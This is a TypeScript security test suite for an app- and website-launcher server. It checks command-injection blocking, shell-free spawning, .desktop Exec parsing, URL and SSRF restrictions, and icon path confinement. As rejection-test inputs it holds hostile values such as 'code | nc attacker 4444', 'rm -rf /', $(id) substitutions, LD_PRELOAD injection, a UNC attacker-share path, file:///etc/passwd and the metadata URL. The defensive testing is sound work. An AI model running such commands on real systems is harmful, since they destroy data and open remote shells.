import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { EventEmitter } from 'node:events';
import type { ChildProcess, SpawnOptions } from 'node:child_process';
import { parseDesktopExec, parseWindowsArguments, unescapeDesktopString } from '../src/execParser';
import {
  canLoadIcon,
  discoverLinuxApps,
  iconPathToDataUri,
  resolveLinuxIconPath,
  type DiscoveredAppInternal
} from '../src/appDiscovery';
import {
  disambiguateDiscoveredApps,
  executeLauncher,
  resolveLauncher,
  validateWebsiteUrl
} from '../src/launcher';
import { ServerConfig } from '../src/types';

type RecordedSpawn = {
  command: string;
  args: string[];
  options: SpawnOptions;
};

type MockChildBehavior = 'spawn' | 'enoent' | 'eacces' | 'exit1' | 'delayed-exit1' | 'sync-throw';

const createMockSpawn = (behavior: MockChildBehavior = 'spawn', delayMs = 20) => {
  const calls: RecordedSpawn[] = [];
  const children: (EventEmitter & { unrefCalled?: boolean })[] = [];

  const spawnFn = ((command: string, args: string[], options: SpawnOptions) => {
    calls.push({ command, args, options });
    if (behavior === 'sync-throw') {
      throw Object.assign(new Error(`spawn ${command} EINVAL`), { code: 'EINVAL' });
    }
    const child = new EventEmitter() as ChildProcess & { unrefCalled?: boolean };
    children.push(child);
    child.unref = () => {
      child.unrefCalled = true;
      return child;
    };
    queueMicrotask(() => {
      if (behavior === 'enoent') {
        const err = Object.assign(new Error(`spawn ${command} ENOENT`), { code: 'ENOENT' });
        child.emit('error', err);
      } else if (behavior === 'eacces') {
        const err = Object.assign(new Error(`spawn ${command} EACCES`), { code: 'EACCES' });
        child.emit('error', err);
      } else if (behavior === 'exit1') {
        child.emit('spawn');
        queueMicrotask(() => child.emit('exit', 1, null));
      } else if (behavior === 'delayed-exit1') {
        child.emit('spawn');
        setTimeout(() => child.emit('exit', 1, null), delayMs);
      } else {
        child.emit('spawn');
      }
    });
    return child;
  }) as unknown as typeof import('child_process').spawn;

  return { spawnFn, calls, children };
};

const baseConfig: ServerConfig = {
  port: 5050,
  allowUnregistered: false,
  allowUnregisteredWebsites: false,
  allowPrivateNetworkWebsites: false,
  launchers: [
    { id: 'brave', name: 'Brave Web Browser', kind: 'app', target: '/usr/bin/brave-browser' },
    { id: 'vscode', name: 'VS Code', kind: 'app', target: 'code' },
    { id: 'youtube', name: 'YouTube', kind: 'website', target: 'https://youtube.com' },
    { id: 'local-router', name: 'Router', kind: 'website', target: 'http://192.168.1.1/' }
  ]
};

const sampleDiscovered: DiscoveredAppInternal[] = [
  {
    id: 'spotify-abc123',
    name: 'Spotify',
    target: '/snap/bin/spotify',
    execCommand: 'env',
    execArgs: [
      'BAMF_DESKTOP_FILE_HINT=/var/lib/snapd/desktop/applications/spotify.desktop',
      '/snap/bin/spotify'
    ]
  },
  {
    id: 'win-calc-xyz',
    name: 'Calculator',
    target: 'shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App'
  },
  {
    id: 'win-lnk-app',
    name: 'My Tool',
    target: 'C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\My Tool.lnk'
  },
  {
    id: 'win-clickonce',
    name: 'ClickOnce App',
    target:
      'C:\\Users\\demo\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\App.appref-ms'
  }
];

test('rejects arbitrary executable targets even if config allowUnregistered were true', () => {
  const permissiveConfig: ServerConfig = { ...baseConfig, allowUnregistered: true };
  const res = resolveLauncher(
    {
      type: 'launch',
      payload: {
        id: 'evil-id',
        name: 'Evil',
        kind: 'app',
        target: 'C:\\Windows\\System32\\cmd.exe'
      }
    },
    { config: permissiveConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(res.ok, false);
});

test('rejects unknown application IDs even when target matches a discovered app target', () => {
  const res = resolveLauncher(
    {
      type: 'launch',
      payload: {
        id: 'not-a-real-id',
        kind: 'app',
        target: 'shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App'
      }
    },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(res.ok, false);
});

test('rejects missing application ID', () => {
  const res = resolveLauncher(
    {
      type: 'launch',
      payload: { kind: 'app', target: '/usr/bin/brave-browser' }
    },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(res.ok, false);
});

test('rejects shell injection payloads on application launch requests', () => {
  for (const payloadTarget of [
    'calc.exe && whoami',
    'brave; rm -rf /',
    'code | nc attacker 4444',
    'code $(id)',
    'code `id`',
    'code\nwhoami'
  ]) {
    const res = resolveLauncher(
      {
        type: 'launch',
        payload: { id: 'vscode', kind: 'app', target: payloadTarget }
      },
      { config: baseConfig, discoveredApps: sampleDiscovered }
    );
    assert.equal(res.ok, false, `Expected rejection for payload: ${payloadTarget}`);
  }
});

test('Windows command injection regression: blocks metacharacters and never uses shell: true', async () => {
  const { spawnFn, calls } = createMockSpawn('spawn');

  const badExec = await executeLauncher(
    {
      kind: 'app',
      id: 'bad-win',
      name: 'Bad Win',
      command: 'C:\\Tools\\app.exe & calc.exe',
      args: [],
      source: 'config'
    },
    { platform: 'win32', spawnFn, existsSync: () => true, spawnObserveMs: 0 }
  );
  assert.equal(badExec.status, 'failed');
  assert.equal(calls.length, 0);

  const goodAppsFolder = await executeLauncher(
    {
      kind: 'app',
      id: 'win-calc-xyz',
      name: 'Calculator',
      command: 'shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App',
      args: [],
      source: 'discovered'
    },
    { platform: 'win32', spawnFn, spawnObserveMs: 0 }
  );
  assert.equal(goodAppsFolder.status, 'unknown');
  assert.equal(calls[0].command, 'explorer.exe');
  assert.deepEqual(calls[0].args, [
    'shell:AppsFolder\\Microsoft.WindowsCalculator_8wekyb3d8bbwe!App'
  ]);
  assert.equal(calls[0].options.shell, false);
});

test('Windows .lnk and .appref-ms shortcuts launch safely without cmd /c start', async () => {
  const { spawnFn, calls } = createMockSpawn('spawn');

  const lnkRes = await executeLauncher(
    {
      kind: 'app',
      id: 'win-lnk-app',
      name: 'My Tool',
      command: 'C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\My Tool.lnk',
      args: [],
      source: 'discovered'
    },
    {
      platform: 'win32',
      spawnFn,
      existsSync: () => true,
      resolveWindowsShortcut: async () => ({
        targetPath: 'C:\\Program Files\\My Tool\\tool.exe',
        arguments: '--profile "User 1" --fast',
        workingDirectory: 'C:\\Program Files\\My Tool'
      }),
      spawnObserveMs: 0
    }
  );
  assert.equal(lnkRes.status, 'accepted');
  assert.equal(calls[0].command, 'C:\\Program Files\\My Tool\\tool.exe');
  assert.deepEqual(calls[0].args, ['--profile', 'User 1', '--fast']);
  assert.equal(calls[0].options.shell, false);
  assert.equal(calls[0].options.cwd, 'C:\\Program Files\\My Tool');

  const missingLnk = await executeLauncher(
    {
      kind: 'app',
      id: 'win-lnk-app',
      name: 'My Tool',
      command: 'C:\\Missing\\Tool.lnk',
      args: [],
      source: 'discovered'
    },
    { platform: 'win32', spawnFn, existsSync: () => false, spawnObserveMs: 0 }
  );
  assert.equal(missingLnk.status, 'failed');
  assert.equal(missingLnk.code, 'ENOENT');

  const clickOnceRes = await executeLauncher(
    {
      kind: 'app',
      id: 'win-clickonce',
      name: 'ClickOnce App',
      command: 'C:\\Users\\demo\\Start Menu\\Programs\\App.appref-ms',
      args: [],
      source: 'discovered'
    },
    { platform: 'win32', spawnFn, existsSync: () => true, spawnObserveMs: 0 }
  );
  assert.equal(clickOnceRes.status, 'accepted');
  assert.equal(calls[1].command, 'rundll32.exe');
  assert.deepEqual(calls[1].args, [
    'dfshim.dll,ShOpenVerbShortcut',
    'C:\\Users\\demo\\Start Menu\\Programs\\App.appref-ms'
  ]);
  assert.equal(calls[1].options.shell, false);
});

test('SEC-04: CommandLineToArgvW backslash/quote rules and UNC shortcut target rejection', async () => {
  assert.deepEqual(parseWindowsArguments('--dir "C:\\My Folder\\\\" --next'), [
    '--dir',
    'C:\\My Folder\\',
    '--next'
  ]);
  assert.deepEqual(parseWindowsArguments('--empty "" --esc "a\\"b" --dbl "x""y"'), [
    '--empty',
    '',
    '--esc',
    'a"b',
    '--dbl',
    'x"y'
  ]);
  assert.deepEqual(parseWindowsArguments('--quoted "C:\\Program Files\\App\\app.exe"'), [
    '--quoted',
    'C:\\Program Files\\App\\app.exe'
  ]);
  assert.equal(parseWindowsArguments('--unterminated "quote'), null);
  assert.equal(parseWindowsArguments('--dangling "C:\\Folder\\"'), null);

  const { spawnFn, calls } = createMockSpawn('spawn');
  const uncShortcut = await executeLauncher(
    {
      kind: 'app',
      id: 'win-lnk-app',
      name: 'UNC Tool',
      command: 'C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\My Tool.lnk',
      args: [],
      source: 'discovered'
    },
    {
      platform: 'win32',
      spawnFn,
      existsSync: () => true,
      resolveWindowsShortcut: async () => ({
        targetPath: '\\\\attacker\\share\\evil.exe',
        arguments: '',
        workingDirectory: ''
      }),
      spawnObserveMs: 0
    }
  );
  assert.equal(uncShortcut.status, 'failed');
  assert.equal(calls.length, 0);

  const invalidTargetShortcut = await executeLauncher(
    {
      kind: 'app',
      id: 'win-lnk-app',
      name: 'Broken Tool',
      command: 'C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\My Tool.lnk',
      args: [],
      source: 'discovered'
    },
    {
      platform: 'win32',
      spawnFn,
      existsSync: (p) => p.endsWith('.lnk'),
      resolveWindowsShortcut: async () => ({
        targetPath: 'C:\\Missing\\target.exe',
        arguments: '',
        workingDirectory: ''
      }),
      spawnObserveMs: 0
    }
  );
  assert.equal(invalidTargetShortcut.status, 'failed');
  assert.equal(invalidTargetShortcut.code, 'ENOENT');
});

test('SEC-01: blocks env-wrapped shell invocations and configured shell -c launchers', async () => {
  assert.equal(parseDesktopExec('env /bin/sh -c "id"'), null);
  assert.equal(parseDesktopExec('/usr/bin/env FOO=bar bash -c "id"'), null);
  assert.equal(parseDesktopExec('env -S "/bin/sh -c id"'), null);
  assert.equal(parseDesktopExec('env LD_PRELOAD=/tmp/x.so /usr/bin/app'), null);

  assert.deepEqual(parseDesktopExec('env FOO=bar /usr/bin/python3 app.py'), {
    command: 'env',
    args: ['FOO=bar', '/usr/bin/python3', 'app.py']
  });

  const { spawnFn, calls } = createMockSpawn('spawn');
  const shellConfigLauncher = await executeLauncher(
    {
      kind: 'app',
      id: 'bad-shell',
      name: 'Bad Shell',
      command: '/bin/sh',
      args: ['-c', 'id'],
      source: 'config'
    },
    { platform: 'linux', spawnFn, existsSync: () => true, spawnObserveMs: 0 }
  );
  assert.equal(shellConfigLauncher.status, 'failed');

  const envShellConfigLauncher = await executeLauncher(
    {
      kind: 'app',
      id: 'bad-env-shell',
      name: 'Bad Env Shell',
      command: '/usr/bin/env',
      args: ['FOO=bar', 'bash', '-c', 'id'],
      source: 'config'
    },
    { platform: 'linux', spawnFn, existsSync: () => true, spawnObserveMs: 0 }
  );
  assert.equal(envShellConfigLauncher.status, 'failed');
  assert.equal(calls.length, 0);

  const validPython = await executeLauncher(
    {
      kind: 'app',
      id: 'py-tool',
      name: 'Python Tool',
      command: 'env',
      args: ['FOO=bar', '/usr/bin/python3', 'app.py'],
      source: 'discovered'
    },
    { platform: 'linux', spawnFn, existsSync: () => true, spawnObserveMs: 0 }
  );
  assert.equal(validPython.status, 'accepted');
  assert.equal(calls[0].command, 'env');
  assert.equal(calls[0].options.shell, false);
});

test('Linux shell metacharacters are rejected during execution', async () => {
  const { spawnFn, calls } = createMockSpawn('spawn');
  for (const cmd of [
    '/usr/bin/app;id',
    '/usr/bin/app|sh',
    '/usr/bin/app$(id)',
    '/usr/bin/app`id`'
  ]) {
    const res = await executeLauncher(
      {
        kind: 'app',
        id: 'bad-linux',
        name: 'Bad',
        command: cmd,
        args: [],
        source: 'config'
      },
      { platform: 'linux', spawnFn, existsSync: () => true, spawnObserveMs: 0 }
    );
    assert.equal(res.status, 'failed');
  }
  assert.equal(calls.length, 0);
});

test('SEC-02: website authorization policy, local/loopback restrictions, and URL validation', () => {
  // Unregistered websites rejected by default (allowUnregisteredWebsites: false).
  const unregPublic = resolveLauncher(
    {
      type: 'launch',
      payload: { id: 'custom-web', kind: 'website', target: 'https://example.com' }
    },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(unregPublic.ok, false);

  // Configured private-LAN website is permitted when resolved via trusted configured ID.
  const configuredLan = resolveLauncher(
    {
      type: 'launch',
      payload: { id: 'local-router', kind: 'website', target: 'http://192.168.1.1/' }
    },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(configuredLan.ok, true);

  // When unregistered websites are enabled, public URLs pass while loopback/link-local/unspecified/private fail by default.
  const openWebConfig: ServerConfig = { ...baseConfig, allowUnregisteredWebsites: true };
  const allowedPublic = resolveLauncher(
    {
      type: 'launch',
      payload: { id: 'custom-web', kind: 'website', target: 'https://example.com' }
    },
    { config: openWebConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(allowedPublic.ok, true);

  for (const blockedLocal of [
    'http://127.0.0.1:8080',
    'http://localhost:3000',
    'http://[::1]/',
    'http://[::ffff:127.0.0.1]/',
    'http://169.254.169.254/latest/meta-data/',
    'http://[fe80::1]/',
    'http://0.0.0.0:5000/',
    'http://[::]/',
    'http://192.168.1.10/',
    'http://10.0.0.1/'
  ]) {
    const res = resolveLauncher(
      { type: 'launch', payload: { id: 'local-web', kind: 'website', target: blockedLocal } },
      { config: openWebConfig, discoveredApps: sampleDiscovered }
    );
    assert.equal(res.ok, false, `Expected rejection for local URL: ${blockedLocal}`);
  }

  // Private LAN allowed only when allowPrivateNetworkWebsites is explicitly true (loopback still blocked).
  const lanEnabledConfig: ServerConfig = {
    ...baseConfig,
    allowUnregisteredWebsites: true,
    allowPrivateNetworkWebsites: true
  };
  assert.equal(
    resolveLauncher(
      {
        type: 'launch',
        payload: { id: 'lan-web', kind: 'website', target: 'http://192.168.1.50:8080' }
      },
      { config: lanEnabledConfig, discoveredApps: sampleDiscovered }
    ).ok,
    true
  );
  assert.equal(
    resolveLauncher(
      {
        type: 'launch',
        payload: { id: 'loop-web', kind: 'website', target: 'http://127.0.0.1:8080' }
      },
      { config: lanEnabledConfig, discoveredApps: sampleDiscovered }
    ).ok,
    false
  );

  // Malformed, credentialed, control-char URLs rejected.
  for (const bad of [
    '',
    'not a url',
    'https://user:pass@example.com',
    'https://user@example.com/path',
    'https://@example.com',
    'https://example.com\n',
    'https://example.com/\r\n',
    'https://example.com/\u0000'
  ]) {
    assert.equal(validateWebsiteUrl(bad).ok, false, `Expected invalid URL: ${JSON.stringify(bad)}`);
    assert.equal(
      resolveLauncher(
        { type: 'launch', payload: { id: 'web-1', kind: 'website', target: bad } },
        { config: openWebConfig, discoveredApps: sampleDiscovered }
      ).ok,
      false
    );
  }
});

test('rejects unsupported URL protocols and blocks URL targets on app requests', () => {
  for (const badProto of [
    'javascript:alert(1)',
    'file:///etc/passwd',
    'data:text/html,<script>alert(1)</script>',
    'ftp://files.example.com/a',
    'ms-msdt:/id PCWDiagnostic'
  ]) {
    const check = validateWebsiteUrl(badProto);
    assert.equal(check.ok, false, `Expected unsupported protocol rejection: ${badProto}`);
  }

  const bypassAttempt = resolveLauncher(
    {
      type: 'launch',
      payload: { id: 'brave', kind: 'app', target: 'https://evil.example.com' }
    },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(bypassAttempt.ok, false);
});

test('valid application launches execute with shell: false across Linux, macOS, and Windows', async () => {
  const linux = createMockSpawn('spawn');
  const resolvedLinux = resolveLauncher(
    { type: 'launch', payload: { id: 'brave', kind: 'app', target: 'brave-browser' } },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(resolvedLinux.ok, true);
  if (resolvedLinux.ok && resolvedLinux.launcher.kind === 'app') {
    assert.equal(resolvedLinux.launcher.command, '/usr/bin/brave-browser');
    const execRes = await executeLauncher(resolvedLinux.launcher, {
      platform: 'linux',
      spawnFn: linux.spawnFn,
      existsSync: () => true,
      spawnObserveMs: 0
    });
    assert.equal(execRes.status, 'accepted');
    assert.equal(linux.calls[0].command, '/usr/bin/brave-browser');
    assert.equal(linux.calls[0].options.shell, false);
  }

  const mac = createMockSpawn('spawn');
  const macRes = await executeLauncher(
    {
      kind: 'app',
      id: 'mac-app',
      name: 'Safari',
      command: '/Applications/Safari.app',
      args: ['--new-window'],
      source: 'discovered'
    },
    { platform: 'darwin', spawnFn: mac.spawnFn, existsSync: () => true, spawnObserveMs: 0 }
  );
  assert.equal(macRes.status, 'accepted');
  assert.equal(mac.calls[0].command, 'open');
  assert.deepEqual(mac.calls[0].args, ['-a', '/Applications/Safari.app', '--args', '--new-window']);
  assert.equal(mac.calls[0].options.shell, false);
});

test('valid website launches open via platform handlers with shell: false', async () => {
  const win = createMockSpawn('spawn');
  const mac = createMockSpawn('spawn');
  const lin = createMockSpawn('spawn');

  const resolved = resolveLauncher(
    { type: 'launch', payload: { id: 'youtube', kind: 'website', target: 'https://youtube.com' } },
    { config: baseConfig, discoveredApps: sampleDiscovered }
  );
  assert.equal(resolved.ok, true);
  if (!resolved.ok) return;

  assert.equal(
    (
      await executeLauncher(resolved.launcher, {
        platform: 'win32',
        spawnFn: win.spawnFn,
        spawnObserveMs: 0
      })
    ).status,
    'accepted'
  );
  assert.equal(win.calls[0].command, 'rundll32.exe');
  assert.deepEqual(win.calls[0].args, ['url.dll,FileProtocolHandler', 'https://youtube.com/']);
  assert.equal(win.calls[0].options.shell, false);

  assert.equal(
    (
      await executeLauncher(resolved.launcher, {
        platform: 'darwin',
        spawnFn: mac.spawnFn,
        spawnObserveMs: 0
      })
    ).status,
    'accepted'
  );
  assert.equal(mac.calls[0].command, 'open');
  assert.deepEqual(mac.calls[0].args, ['https://youtube.com/']);
  assert.equal(mac.calls[0].options.shell, false);

  assert.equal(
    (
      await executeLauncher(resolved.launcher, {
        platform: 'linux',
        spawnFn: lin.spawnFn,
        spawnObserveMs: 0
      })
    ).status,
    'accepted'
  );
  assert.equal(lin.calls[0].command, 'xdg-open');
  assert.deepEqual(lin.calls[0].args, ['https://youtube.com/']);
  assert.equal(lin.calls[0].options.shell, false);
});

test('SEC-06: child-process sync throw, ENOENT, EACCES, immediate/delayed exits, and listener cleanup', async () => {
  const syncErr = createMockSpawn('sync-throw');
  const res0 = await executeLauncher(
    { kind: 'app', id: 'vscode', name: 'VS Code', command: 'code', args: [], source: 'config' },
    { platform: 'linux', spawnFn: syncErr.spawnFn, spawnObserveMs: 10 }
  );
  assert.equal(res0.status, 'failed');
  assert.equal(res0.code, 'EINVAL');

  const enoent = createMockSpawn('enoent');
  const res1 = await executeLauncher(
    { kind: 'app', id: 'vscode', name: 'VS Code', command: 'code', args: [], source: 'config' },
    { platform: 'linux', spawnFn: enoent.spawnFn, spawnObserveMs: 10 }
  );
  assert.equal(res1.status, 'failed');
  assert.equal(res1.code, 'ENOENT');

  const eacces = createMockSpawn('eacces');
  const res2 = await executeLauncher(
    { kind: 'app', id: 'vscode', name: 'VS Code', command: 'code', args: [], source: 'config' },
    { platform: 'linux', spawnFn: eacces.spawnFn, spawnObserveMs: 10 }
  );
  assert.equal(res2.status, 'failed');
  assert.equal(res2.code, 'EACCES');

  const exit1 = createMockSpawn('exit1');
  const res3 = await executeLauncher(
    {
      kind: 'app',
      id: 'mac',
      name: 'Missing',
      command: 'NoSuchApp.app',
      args: [],
      source: 'discovered'
    },
    { platform: 'darwin', spawnFn: exit1.spawnFn, spawnObserveMs: 50 }
  );
  assert.equal(res3.status, 'failed');

  // Delayed non-zero exit within observe window (e.g. open -a / xdg-open taking 80ms to fail).
  const delayed = createMockSpawn('delayed-exit1', 40);
  const res4 = await executeLauncher(
    {
      kind: 'app',
      id: 'mac',
      name: 'Missing',
      command: 'NoSuchApp.app',
      args: [],
      source: 'discovered'
    },
    { platform: 'darwin', spawnFn: delayed.spawnFn, spawnObserveMs: 120 }
  );
  assert.equal(res4.status, 'failed');

  // Listeners are cleaned up after settlement; late error events do not throw unhandled error.
  const normal = createMockSpawn('spawn');
  const res5 = await executeLauncher(
    { kind: 'app', id: 'vscode', name: 'VS Code', command: 'code', args: [], source: 'config' },
    { platform: 'linux', spawnFn: normal.spawnFn, spawnObserveMs: 10 }
  );
  assert.equal(res5.status, 'accepted');
  const child = normal.children[0];
  assert.equal(child.listenerCount('exit'), 0);
  assert.equal(child.listenerCount('spawn'), 0);
  assert.doesNotThrow(() => child.emit('error', new Error('late error')));
});

test('prevents configured launcher ID collisions from silently overriding unrelated shortcuts', () => {
  const collidingDiscovered: DiscoveredAppInternal[] = [
    { id: 'brave', name: 'Other Brave', target: '/opt/other/brave' }
  ];
  const deduped = disambiguateDiscoveredApps(collidingDiscovered, baseConfig.launchers);
  assert.notEqual(deduped[0].id, 'brave');

  const kindCollision1 = resolveLauncher(
    { type: 'launch', payload: { id: 'brave', kind: 'website', target: 'https://brave.com' } },
    { config: baseConfig, discoveredApps: deduped }
  );
  assert.equal(kindCollision1.ok, false);

  const kindCollision2 = resolveLauncher(
    { type: 'launch', payload: { id: 'youtube', kind: 'app', target: 'youtube-app' } },
    { config: baseConfig, discoveredApps: deduped }
  );
  assert.equal(kindCollision2.ok, false);

  const urlCollision = resolveLauncher(
    { type: 'launch', payload: { id: 'youtube', kind: 'website', target: 'https://evil.example' } },
    { config: baseConfig, discoveredApps: deduped }
  );
  assert.equal(urlCollision.ok, false);
});

test('SEC-05A: parses Linux .desktop Exec field codes (%i, %c, %k, %% and file codes) and string escapes', () => {
  assert.equal(unescapeDesktopString('My\\sApp\\t\\\\v1'), 'My App\t\\v1');

  assert.deepEqual(
    parseDesktopExec('/usr/bin/myapp %i --title %c --desktop %k --pct=100%% %U', {
      name: 'My App',
      icon: 'myapp-icon',
      desktopFilePath: '/usr/share/applications/myapp.desktop'
    }),
    {
      command: '/usr/bin/myapp',
      args: [
        '--icon',
        'myapp-icon',
        '--title',
        'My App',
        '--desktop',
        '/usr/share/applications/myapp.desktop',
        '--pct=100%'
      ]
    }
  );

  // When icon is absent, %i expands to nothing without leaving dangling flags.
  assert.deepEqual(parseDesktopExec('/usr/bin/myapp %i %f', { name: 'My App' }), {
    command: '/usr/bin/myapp',
    args: []
  });

  // Attached file code option is dropped cleanly rather than leaving --file=
  assert.deepEqual(parseDesktopExec('/usr/bin/myapp --file=%u %F'), {
    command: '/usr/bin/myapp',
    args: []
  });

  assert.deepEqual(parseDesktopExec('"/opt/My App/my-app" --flag="hello world" --pct=100%% %U'), {
    command: '/opt/My App/my-app',
    args: ['--flag=hello world', '--pct=100%']
  });

  assert.deepEqual(
    parseDesktopExec('/usr/bin/app --arg="quoted \\"inner\\" \\\\slash" \\escaped\\ space %f'),
    { command: '/usr/bin/app', args: ['--arg=quoted "inner" \\slash', 'escaped space'] }
  );

  // Flatpak and Snap entries
  assert.deepEqual(
    parseDesktopExec(
      '/usr/bin/flatpak run --branch=stable --arch=x86_64 --command=brave --file-forwarding com.brave.Browser @@u %U @@'
    ),
    {
      command: '/usr/bin/flatpak',
      args: [
        'run',
        '--branch=stable',
        '--arch=x86_64',
        '--command=brave',
        '--file-forwarding',
        'com.brave.Browser'
      ]
    }
  );

  assert.deepEqual(
    parseDesktopExec(
      'env BAMF_DESKTOP_FILE_HINT=/var/lib/snapd/desktop/applications/spotify.desktop /snap/bin/spotify %U'
    ),
    {
      command: 'env',
      args: [
        'BAMF_DESKTOP_FILE_HINT=/var/lib/snapd/desktop/applications/spotify.desktop',
        '/snap/bin/spotify'
      ]
    }
  );

  for (const invalidExec of [
    '',
    '"/unterminated/quote',
    "'/single/quoted/app'",
    '/usr/bin/app %z',
    '/usr/bin/app "--flag=%i"',
    '/bin/sh -c "brave && whoami"',
    'bash -c "echo hi"',
    '/usr/bin/app; rm -rf /',
    '/usr/bin/app && evil',
    '/usr/bin/app | cat',
    '/usr/bin/app $(whoami)',
    '/usr/bin/app `whoami`',
    '/usr/bin/app "$HOME"'
  ]) {
    assert.equal(parseDesktopExec(invalidExec), null, `Expected null for Exec=${invalidExec}`);
  }
});

test('SEC-03: restricts Linux icon resolution and icon loading to approved roots and size limits', () => {
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'tapbridge-sec03-'));
  try {
    const approvedDir = path.join(tmpRoot, 'icons');
    const outsideDir = path.join(tmpRoot, 'outside');
    fs.mkdirSync(approvedDir, { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });

    const validPng = path.join(approvedDir, 'valid.png');
    const secretPng = path.join(outsideDir, 'secret.png');
    const oversizedPng = path.join(approvedDir, 'huge.png');
    fs.writeFileSync(validPng, Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
    fs.writeFileSync(secretPng, Buffer.from([0x89, 0x50, 0x4e, 0x47]));
    fs.writeFileSync(oversizedPng, Buffer.alloc(301 * 1024, 1));

    const resolvedValid = resolveLinuxIconPath(validPng, { iconDirs: [approvedDir] });
    assert.equal(resolvedValid, fs.realpathSync(validPng));
    assert.ok(
      iconPathToDataUri(validPng, { approvedRoots: [approvedDir] })?.startsWith(
        'data:image/png;base64,'
      )
    );

    // Outside path & traversal rejected.
    assert.equal(resolveLinuxIconPath('/etc/secret.png', { iconDirs: [approvedDir] }), undefined);
    assert.equal(
      resolveLinuxIconPath(path.join(approvedDir, '..', 'outside', 'secret.png'), {
        iconDirs: [approvedDir]
      }),
      undefined
    );
    assert.equal(canLoadIcon(secretPng, { approvedRoots: [approvedDir] }), false);

    // Oversized & missing icons rejected without throwing.
    assert.equal(canLoadIcon(oversizedPng, { approvedRoots: [approvedDir] }), false);
    assert.equal(
      resolveLinuxIconPath(path.join(approvedDir, 'missing.png'), { iconDirs: [approvedDir] }),
      undefined
    );

    // Symlink escape vs symlink inside approved root (using mock realpathSync so it runs deterministically on Windows/Linux).
    const symlinkInside = path.join(approvedDir, 'link-inside.png');
    const symlinkEscape = path.join(approvedDir, 'link-escape.png');
    fs.writeFileSync(symlinkInside, Buffer.from([1, 2, 3]));
    fs.writeFileSync(symlinkEscape, Buffer.from([1, 2, 3]));
    const fakeRealpath = (p: string) => {
      if (p === symlinkInside) return fs.realpathSync(validPng);
      if (p === symlinkEscape) return fs.realpathSync(secretPng);
      return fs.realpathSync(p);
    };
    assert.equal(
      resolveLinuxIconPath(symlinkInside, { iconDirs: [approvedDir], realpathSync: fakeRealpath }),
      fs.realpathSync(validPng)
    );
    assert.equal(
      resolveLinuxIconPath(symlinkEscape, { iconDirs: [approvedDir], realpathSync: fakeRealpath }),
      undefined
    );
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }
});

test('SEC-05B: discovers symlinked .desktop entries safely within approved roots and stops symlink cycles', () => {
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'tapbridge-sec05-'));
  try {
    const appsDir = path.join(tmpRoot, 'applications');
    const flatpakExportDir = path.join(tmpRoot, 'flatpak-app');
    const outsideDir = path.join(tmpRoot, 'outside');
    const iconDir = path.join(tmpRoot, 'icons');
    fs.mkdirSync(appsDir, { recursive: true });
    fs.mkdirSync(flatpakExportDir, { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });
    fs.mkdirSync(iconDir, { recursive: true });

    const validDesktop = path.join(flatpakExportDir, 'com.example.App.desktop');
    const escapedDesktop = path.join(outsideDir, 'evil.desktop');
    const linkToValid = path.join(appsDir, 'valid-symlink.desktop');
    const linkToOutside = path.join(appsDir, 'escape-symlink.desktop');
    const cycleDir = path.join(appsDir, 'cycle');
    fs.mkdirSync(cycleDir, { recursive: true });

    fs.writeFileSync(
      validDesktop,
      '[Desktop Entry]\nType=Application\nName=Example\\sApp\nExec=/usr/bin/example %c\n'
    );
    fs.writeFileSync(
      escapedDesktop,
      '[Desktop Entry]\nType=Application\nName=Evil\nExec=/usr/bin/evil\n'
    );
    fs.writeFileSync(linkToValid, '');
    fs.writeFileSync(linkToOutside, '');

    const realValid = fs.realpathSync(validDesktop);
    const realOutside = fs.realpathSync(escapedDesktop);
    const realApps = fs.realpathSync(appsDir);
    const fakeRealpath = (p: string) => {
      if (p === linkToValid) return realValid;
      if (p === linkToOutside) return realOutside;
      if (p === cycleDir) return realApps; // simulates directory symlink cycle back to parent
      return fs.realpathSync(p);
    };

    const apps = discoverLinuxApps({
      desktopDirs: [appsDir],
      approvedDesktopRoots: [appsDir, flatpakExportDir],
      iconDirs: [iconDir],
      approvedIconRoots: [iconDir],
      realpathSync: fakeRealpath
    });

    assert.equal(apps.length, 1);
    assert.equal(apps[0].name, 'Example App');
    assert.equal(apps[0].execCommand, '/usr/bin/example');
    assert.deepEqual(apps[0].execArgs, ['Example App']);
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }
});
